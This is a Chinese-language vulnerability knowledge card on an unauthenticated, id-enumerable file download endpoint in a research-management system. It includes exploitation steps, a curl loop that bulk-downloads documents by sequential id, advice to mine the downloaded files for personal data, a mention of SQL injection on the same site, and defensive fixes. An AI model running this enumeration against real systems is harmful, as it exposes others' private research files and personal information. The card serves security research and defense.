---
id: web-generic-auth-research-mgmt-oa-download-id-unauth-file-download
title: 科研管理系统 /business/oa/download.download 未授权按 id 遍历下载科研文档
type: scenario
domain: web
path: web/generic/auth
technique: research-mgmt-oa-download-id-missing-auth-enumeration
aliases:
- 科研管理系统未授权下载
- oa/download.download
- download.download?id=
- 科研文件 id 遍历
- 未授权任意文件下载
tags:
- java
- jsp
- auth
- idor
- file-download
- research-management
- unauthenticated
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V834
  verified_at: '2026-11-15T22:44:07+08:00'
  notes: 已对照原文及 img/10-14 核对：img14 显示未登录经 WebVPN /http/<hex>/business/oa/download.download?id=97 直接下载 .doc 列表，原文明确『无需登录，遍历id就可以对科研文件进行下载』；img12 显示 notifyView.jsp 拼接 SQL（时间盲注）与原文一致，卡内明确 SQLi 未取数不单独成链。已把『自增数字』改为『数字型可顺序遍历』。未验证点：未复跑文件下载；系统厂商/版本未知，无 affected_versions。dedup 与路径穿越类下载卡判 new 成立（本卡根因是缺登录态/对象级授权而非路径穿越）；dup-scan 无涉及 pair。
---

## 一句话结论

科研管理系统的 `/business/oa/download.download?id=<数字>` 下载接口在未登录状态下即可按顺序 id 取回任意科研文档，服务端既不校验登录态也不校验文件归属，遍历 id 即可批量下载他人的科研文件。

## 原理

- **下载接口缺少鉴权与对象级授权**：`download.download` 只按请求参数 `id` 查询附件记录并回写文件流，没有要求登录会话，也没有比对当前用户与文件属主/项目的关系。
- **id 可预测**：附件主键为数字型（示例 `id=97`），可顺序遍历相邻值命中其他用户上传的 `.doc` 等科研文档。
- **为何危害成立**：科研管理系统集中存放项目申报书、评审材料、合同与研究报告，通常包含未公开的研究内容与个人信息；未授权下载即构成实质性数据泄露。
- 该系统同一站点的 `/business/notifyView.jsp?notifyId=` 还存在拼接 SQL（Oracle 时间盲注）问题，说明整体缺乏统一的安全编码与鉴权，但 SQLi 未取到数据，本卡只收可实际下载文件的这条链。

## 触发条件

- 目标部署该科研管理系统，`/business/oa/download.download` 路由可达。
- 附件 id 连续且对应真实文件。
- 无需登录或仅需任意低权限会话（本文为无需登录）。

## 利用步骤

1. 访问登录页或通过 WebVPN 进入系统，确认 `/business/oa/download.download?id=97` 可直接请求。
2. 浏览器/curl 不带 Cookie 请求该 URL，确认返回文件流（Content-Disposition 附件、`.doc` 内容）。
3. 从小到大遍历 id，按响应长度/Content-Type 过滤有效文件，保存到本地。
4. 对下载到的文档做关键词与元数据检索（项目名称、人名、单位、联系方式），扩展目标信息。

## PoC

```bash
# 未登录直接下载
curl -s -o out_97.doc 'http://target/business/oa/download.download?id=97'

# 批量遍历
for i in $(seq 1 200); do
  curl -s -o "out_$i.doc" "http://target/business/oa/download.download?id=$i"
done
```

原文在 WebVPN 加密路径下请求该接口（`/http/<hex>/business/oa/download.download?id=97`），无需登录即可下载科研文档。

## 变体与关联

- 若接口要求登录，可注册/借用低权限账号后继续按 id 遍历（对象级授权缺失仍成立）。
- 同类系统常见组合：`notifyView.jsp` 等 JSP 拼接 SQL 注入（本文为 Oracle 时间盲注，未取到数据，未单独建卡）。
- 关联通用模式：[[web-generic-static-upload-path-join-download-id-photo-bulk]]（响应泄露路径后拼下载路由）、[[web-generic-auth-resume-download-unmasked-pii-leak]]（下载路径未脱敏）。

## 检测与防御

- 下载接口强制登录与对象级授权：校验当前用户对文件所属项目/部门的访问权，禁止仅凭自增 id 取文件。
- 使用不可预测的文件标识（UUID）与一次性签名 URL，下载路由统一走鉴权网关。
- 监控未登录或单账号短时间连续递增 id 的下载请求；对批量下载告警与限速。
- 修复同站点 JSP 拼接 SQL（预编译），统一做输入校验与最小权限数据库账号。
